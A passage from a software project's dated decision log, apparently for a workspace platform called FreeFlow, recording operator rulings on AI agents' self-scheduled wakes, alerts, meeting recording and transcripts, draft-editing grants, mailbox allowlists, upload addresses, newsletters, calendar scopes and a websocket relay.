  guest's invitation comes from. This reverses the spec's "no email" rule for the page; ids and calendar names
  stay hidden.

## 2026-11-20 — Agents that wake themselves (`docs/specs/agent-self-wake.md`)

- **An agent may schedule a wake for itself with no sponsor check** (`schedule_wake`, `list_wakes`, `cancel_wake`);
  waking another agent keeps the sponsor rule (operator ruling).
- **Self-wakes are one-time only** and answer in the thread of the turn that scheduled them (operator ruling).
- **Limits: 10 pending per agent, 1 minute to 365 days ahead, 100 self-woken turns per agent a day** (operator ruling).
- **No sponsor approval**; the sponsor sees and cancels them on the Automations page (operator ruling).

## 2026-11-22 — Agent alerts in the suite bar (`show_alert`)

- **An alert is an event like any other** (operator ruling): `alert.created` for one account and `alert.closed` when
  that person closes it, in the organization's event log, delivered by websocket push to the person's suite bars.
- **An alert goes only to the agent's owner or the person who asked** (operator ruling): the in-app assistant's
  person, a personal agent's sponsor, or the person whose request started a shared agent's turn (who must share a
  channel with it), else its owner. The tool names no recipient. Telling other members is a Chat message.

## 2026-11-22 — Meet recording and agents (`docs/specs/meetings.md` R8–R10)

- **Anyone in a meeting can turn recording on** (operator ruling). Recording always makes a transcript too.
- **Recordings and transcripts are stored in Docs**, in a global **Meetings** folder in Organization files, one folder
  per meeting session (operator ruling). This is Meet phase 4.
- **Every meeting's folder is open to the whole organization, private huddles included** (operator ruling). An
  attendees-only folder was asked for first, but Docs gives every folder under Organization files the `org` grant.
- **Summaries come from agents in phase 5** (operator ruling): an agent joins, turns recording on itself, and
  afterwards writes the meeting notes into the meeting's folder. RTK's own summary is not used.
## 2026-11-22 — Agents picked in the Build page edit the author's draft (`docs/specs/user-apps.md` §9.6)

- **Any agent the author picks can edit the author's app** (operator ruling, Scott): a shared agent picked in the
  Build page's panel and asked about the draft open there becomes an editor of that draft. Before this, a shared agent
  only ever edited its own copy, so the author's preview never showed its work.
- **Only the author's own signed-in turn grants it.** The grant is made by the Worker when the author sends the turn,
  never from an agent's claim of who asked (`x-flow-invoked-by` is a claim, so it only picks among drafts the agent
  may already edit). The author sees the editors on the Build page and can remove one.
- **An editor tries the draft with its own access, not the author's.** Its dev-install calls carry the editor's ticket,
  so an agent never reaches the author's data through an app it edits (§9.3, §11).

## 2026-11-23 — Agents remember through events (task 32; `docs/specs/agents.md` §6.1, `docs/specs/meetings.md` §1.6)

- **Everything an agent does is an event; its memory stays its own** (operator ruling, Scott). Meet logs
  `meet.agent.joined` and `meet.ended` as the agent's own events. Agents get `search_events` to look back through the
  log as the turn's account: a personal agent sees its sponsor's events, a shared agent its own and those of the person
  who asked, nobody else's. The server writes nothing into an agent's memory.
- **Meeting notes are a built-in automation, not a server turn** (operator ruling). It is made the first time an agent
  is sent to a meeting, owned by its sponsor, visible in Automations, and people can edit or delete it (a deletion is
  remembered, so it is not made again). It tells the agent to write the notes, save them in the meeting's folder as the
  sender (`save_meeting_notes`) and add a memory entry. It replaces the phase 5 Notes turn, so there is one summary.
- **Automations can be edited** (needed for the above): the owner changes the name and a wake's prompt or a post's
  message; what it listens to and whom it wakes stay.
- **A server-made `consumerOwn` automation may act on the events of any agent its owner sponsors**, shared ones too, so
  a shared agent's Meeting notes work like a personal agent's. Requests cannot set `consumerOwn`.

## 2026-11-23 — Agents in Meet meetings (`docs/specs/meetings.md` §1.6, phase 5)

- **No live transcript for agents** (operator ruling): RTK gives an agent the live transcript only when every speaker's
  preset has live transcription on, which would transcribe every meeting. Agents work from the saved transcript and the
  meeting's chat.
- **Agents join a meeting only when someone sends them** (operator ruling): no automatic note takers in DM huddles.

## 2026-11-23 — Meet transcripts: RTK transcribes every session (`docs/specs/meetings.md` R7a)

- **Every Meet room is created with RTK's `transcribe_on_end` on; only a recorded session's transcript is kept**
  (operator ruling, amends R7). A local test showed RTK makes a post-meeting transcript only when it was on before the
  session began: turning it on when Record is pressed (phase 4's design) gave empty transcripts in production.
  Recording stays opt-in; unrecorded sessions' transcripts are dropped by us, though RTK keeps its copy 7 days.

## 2026-11-23 — A sponsor's own addresses may always mail their assistant (`docs/specs/agents.md` §1.1)

- **The sponsor's own addresses are always allowed** (operator ruling, Scott; amends 2026-11-11 "Assistant mail is
  opt-in"): their FreeFlow address and every mail and calendar account they connected, without being typed into the
  allowlist. The allowlist is now only for other senders. Why: invitations reach an assistant's calendar through its
  mailbox check, and a person inviting their assistant from their own Google calendar should not have to list
  themself first.
- **So every hosted personal agent's mailbox is checked every ten minutes** once its sponsor has an address, and an
  email invitation it keeps goes on its own calendar. Answering mail on its own stays off by default.

## 2026-11-23 — Hosted apps take a local file through an upload address, not base64 (`docs/specs/user-apps.md` §8.1)

- **An agent's local file reaches a hosted app through a one-use address the app's tool returns** (Taskboard #33), as
  Docs' `upload_file` does: the platform signs it for one caller and one of the app's own routes, and serves it on the
  app's host, so the app's own route checks and stores the bytes. Base64 in a tool call stays ruled out (context cost).
- **The address is the credential, for five minutes and one use**; its caller's membership and scopes are checked
  again when the bytes arrive. Used ids are kept in memory, as door keys are (a restart could allow a second use by
  the same caller, to the same route, within the five minutes).

## 2026-11-29 — People: the organization's leads, prospects and customers (`docs/specs/people.md` §2)

- **People and lists belong to the organization**, not to one account, and are kept apart from each person's own
  Contacts (operator rulings, Scott). Their screen is a view of the Contacts app for now.
- **One set of stages for the whole organization** (Lead, Prospect, Customer to start); a person has one or none, and
  every list uses the same set.
- **Community email leaves Chat completely**; the old Chat behaviour need not be kept. Its renderer and send loop are a
  broadcast module of their own that Chat does not know about; newsletter sending to People lists is a later phase.

## 2026-11-29 — People newsletters: an opt-out flag, sent through Cloudflare (`docs/specs/people.md` §13)

- **An opt-out flag on each person, off by default, which the unsubscribe flow turns on** (operator ruling, Scott), not a
  subscription status per list: someone who unsubscribes gets no email from any of the organization's lists. Adds and
  imports never turn it off; only an owner or admin can.
- **Newsletters go through Cloudflare Email Service** (operator ruling), from FreeFlow's address with the From name the
  sender chooses and Reply-To the sender. Owners and admins send, since the email reaches people outside the
  organization in its name.

## 2026-12-01 — Google Calendar through the REST API with `calendar.events` (`docs/specs/calendar.md` §13)

- **Google Calendar reads and writes through Calendar API v3, not Google's CalDAV endpoint** (Scott). CalDAV needs the full
  `calendar` scope, which the OAuth project is not verified for ("Google hasn't verified this app"); `calendar.events` is.
- **Accepted cost: a Google account shows its primary calendar only**, since `calendar.events` cannot list calendars.
  Accounts connected through CalDAV keep it until they reconnect.

## 2026-12-07 — The Worker speaks the native apps' one-socket protocol (Taskboard task 80)

- **Old clients' plain `/v1/ws` is relayed by the Worker, not fixed by a native release** (Scott: an iOS release is very
  hard). Since the move to Cloudflare the native apps got no live events (404 on `/v1/ws`). The relay holds one client
  socket and one per organization in the Worker request, and pings the client every 30 s. The native one-socket-per-
  organization change (local branch `native/socket-per-org-wip`) can ship with a later release; the relay stays for
  apps that have not updated.

## 2026-12-07 — The Welcome page moves to freeflow.im (Taskboard task 81)

- **freeflow.im shows the FreeFlow Welcome page; a signed-out visitor at app.freeflow.im goes straight to Log in**
  (Scott). The generic list of Freeflow tools that was freeflow.im's home page moves to freeflow.im/tools.

## 2026-12-08 — Docs links in Chat: share with the channel, cards from Docs' own preview (Taskboard task 83)

- **The share bar shares with the channel (`channel:<id>` grant), not with each member** (Scott). People who join
  later can open the file, and people who leave lose it; the grant posts no extra "shared" line in Chat.
- **Cards use a small preview Docs builds on request (text, cells, first slide, picture), not stored images.** Docs
  already makes these previews; stored thumbnails would need rendering, storage and refresh on every edit.
